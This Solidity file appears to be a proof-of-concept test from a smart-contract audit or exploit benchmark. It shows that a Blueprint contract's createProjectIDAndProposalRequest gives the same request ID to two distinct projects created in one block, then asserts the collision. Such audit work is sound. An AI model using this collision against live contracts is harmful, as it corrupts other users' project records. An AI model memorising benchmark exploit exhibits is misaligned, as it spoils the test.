// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);
        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://app.crestal.network";

        // Same block, same user, same base64RecParam, two DISTINCT projectIds.
        // requestID omits projectId and serverURL, so the two requests collide.
        vm.startPrank(user);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(p1, rec, url);
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(p2, rec, url);
        vm.stopPrank();

        assertTrue(p1 != p2, "projects must be distinct");
        assertEq(r1, r2, "proposal requestIDs collided across distinct projects");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, stored2, "distinct projects share the same requestProposalID");
    }
}

